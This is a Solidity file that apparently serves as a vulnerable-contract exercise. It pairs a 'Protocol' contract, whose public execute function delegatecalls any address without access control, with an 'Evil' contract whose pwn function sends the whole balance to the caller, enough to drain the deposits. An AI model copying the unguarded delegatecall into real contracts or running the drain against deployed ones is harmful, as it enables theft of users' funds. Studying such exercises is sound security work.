// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract Evil {
    function pwn() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}

contract Protocol {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {}

    function execute(address target, bytes calldata data) external {
        (bool ok, ) = target.delegatecall(data);
        require(ok, "exec failed");
    }

    receive() external payable {}
}
